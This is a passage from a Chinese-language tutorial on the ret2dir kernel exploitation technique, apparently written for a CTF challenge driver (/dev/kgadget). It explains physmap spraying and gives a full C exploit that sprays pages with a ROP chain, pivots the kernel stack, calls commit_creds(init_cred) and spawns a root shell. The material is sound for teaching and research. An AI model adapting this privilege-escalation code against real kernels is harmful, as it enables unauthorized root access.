**我们为用户空间所分配的每一张内存页，在内核空间中都能通过这块内存区域访问到**，因此我们只需要在用户空间布置恶意数据，之后再在内核空间的这块区域中找到我们的用户空间数据对应的内核空间地址即可，这便是 `ret2dir` ——**通过内核空间地址访问到用户空间数据**。

但是这段内存十分庞大，有64TB的大小，我们怎么才能确保搜索到存放我们`payload`的地址呢？答案就是尽可能的填充，使得我们用户空间的`payload`尽可能的大，那么我们搜索到的几率也会增大。

别看这个内存这么大,但是调试就可以发现真正初始化了的并不算多

```
0xffff888000000000 0xffff888000099000 rw-p    99000      0 [pt_ffff888000000]
0xffff888000099000 0xffff88800009a000 r--p     1000      0 [pt_ffff888000099]
0xffff88800009a000 0xffff88800009b000 r-xp     1000      0 [pt_ffff88800009a]
0xffff88800009b000 0xffff888001000000 rw-p   f65000      0 [pt_ffff88800009b]
0xffff888001000000 0xffff888001e03000 r--p   e03000      0 [pt_ffff888001000]
0xffff888001e03000 0xffff888002000000 rw-p   1fd000      0 [pt_ffff888001e03]
0xffff888002000000 0xffff8880029f7000 r--p   9f7000      0 [pt_ffff888002000]
0xffff8880029f7000 0xffff88800302f000 rw-p   638000      0 [pt_ffff8880029f7]
0xffff88800302f000 0xffff888003030000 r--p     1000      0 [pt_ffff88800302f]
0xffff888003030000 0xffff888003b94000 rw-p   b64000      0 [pt_ffff888003030]
0xffff888003b94000 0xffff888003b95000 r--p     1000      0 [pt_ffff888003b94]
0xffff888003b95000 0xffff8880051a8000 rw-p  1613000      0 [pt_ffff888003b95]
0xffff8880051a8000 0xffff8880051aa000 r--p     2000      0 [pt_ffff8880051a8]
0xffff8880051aa000 0xffff88800ffe0000 rw-p  ae36000      0 [pt_ffff8880051aa]
```

而我们通过mmap映射的一般会**出现在具有对应权限的段**例如`pt_ffff8880029f7`或`pt_ffff8880051aa`之类的

我们只要进行大量的页喷射,命中概率就会很大

因为15000个页就能占据`0x3A98000`的内存空间,那么在`0xffff888000000000+0x7000000`这附近命中率就很高了

如果不放心可以映射更多

**exp:**

```c
#define _GNU_SOURCE
#include <unistd.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>

size_t  prepare_kernel_cred = 0xffffffff810c9540;
size_t  commit_creds = 0xffffffff810c92e0;
size_t  init_cred = 0xffffffff82a6b700;
size_t  pop_rdi_ret = 0xffffffff8108c6f0;
size_t  pop_rax_ret = 0xffffffff810115d4;
size_t  pop_rsp_ret = 0xffffffff811483d0;
size_t  swapgs_restore_regs_and_return_to_usermode = 0xffffffff81c00fb0 + 27;
size_t  add_rsp_0xe8_pop_rbx_pop_rbp_ret = 0xffffffff812bd353;
size_t  add_rsp_0xd8_pop_rbx_pop_rbp_ret = 0xffffffff810e7a54;
size_t  add_rsp_0xa0_pop_rbx_pop_r12_pop_r13_pop_rbp_ret = 0xffffffff810737fe;
size_t  ret = 0xffffffff8108c6f1;

void    (*kgadget_ptr)(void);
size_t  *physmap_spray_arr[16000];
size_t  page_size;
size_t     try_hit;
int     dev_fd;

size_t user_cs, user_ss, user_rflags, user_sp;

void saveStatus(void)
{
    __asm__("mov user_cs, cs;"
            "mov user_ss, ss;"
            "mov user_sp, rsp;"
            "pushf;"
            "pop user_rflags;"
            );
    printf("\033[34m\033[1m[*] Status has been saved.\033[0m\n");
}

void errExit(char * msg)
{
    printf("\033[31m\033[1m[x] Error : \033[0m%s\n", msg);
    exit(EXIT_FAILURE);
}

void getRootShell(void)
{
    puts("\033[32m\033[1m[+] Backing from the kernelspace.\033[0m");

    if(getuid())
    {
        puts("\033[31m\033[1m[x] Failed to get the root!\033[0m");
        exit(-1);
    }

    puts("\033[32m\033[1m[+] Successful to get the root. Execve root shell now...\033[0m");
    system("/bin/sh");
    exit(0);// to exit the process normally instead of segmentation fault
}

void constructROPChain(size_t *rop)
{
    int idx = 0;

    // gadget to trigger pt_regs and for slide
    for (; idx < (page_size / 8 - 0x30); idx++)
        rop[idx] = add_rsp_0xa0_pop_rbx_pop_r12_pop_r13_pop_rbp_ret;

    // more normal slide code
    for (; idx < (page_size / 8 - 0x10); idx++)
        rop[idx] = ret;

    // rop chain
    rop[idx++] = pop_rdi_ret;
    rop[idx++] = init_cred;
    rop[idx++] = commit_creds;
    rop[idx++] = swapgs_restore_regs_and_return_to_usermode;
    rop[idx++] = *(size_t*) "arttnba3";
    rop[idx++] = *(size_t*) "arttnba3";
    rop[idx++] = (size_t) getRootShell;
    rop[idx++] = user_cs;
    rop[idx++] = user_rflags;
    rop[idx++] = user_sp;
    rop[idx++] = user_ss;
}

int main(int argc, char **argv, char **envp)
{
    saveStatus();

    dev_fd = open("/dev/kgadget", O_RDWR);
    if (dev_fd < 0)
        errExit("dev fd!");

    page_size = sysconf(_SC_PAGESIZE);

    // construct per-page rop chain
    physmap_spray_arr[0] = mmap(NULL, page_size, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    constructROPChain(physmap_spray_arr[0]);

    // spray physmap, so that we can easily hit one of them
    puts("[*] Spraying physmap...");
    for (int i = 1; i < 15000; i++)
    {
        physmap_spray_arr[i] = mmap(NULL, page_size, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (!physmap_spray_arr[i])
            errExit("oom for physmap spray!");
        memcpy(physmap_spray_arr[i], physmap_spray_arr[0], page_size);
    }

    puts("[*] trigger physmap one_gadget...");
    //sleep(5);

    try_hit = 0xffff888000000000 + 0x7000000;
    __asm__(
        "mov r15,   0xbeefdead;"
        "mov r14,   0x11111111;"
        "mov r13,   0x22222222;"
        "mov r12,   0x33333333;"
        "mov rbp,   0x44444444;"
        "mov rbx,   0x55555555;"
        "mov r11,   0x66666666;"
        "mov r10,   0x77777777;"
        "mov r9,    pop_rsp_ret;"   // stack migration again
        "mov r8,    try_hit;"
        "mov rax,   0x10;"
        "mov rcx,   0xaaaaaaaa;"
        "mov rdx,   try_hit;"
        "mov rsi,   0x1bf52;"
        "mov rdi,   dev_fd;"
        "syscall"
    );
}
```
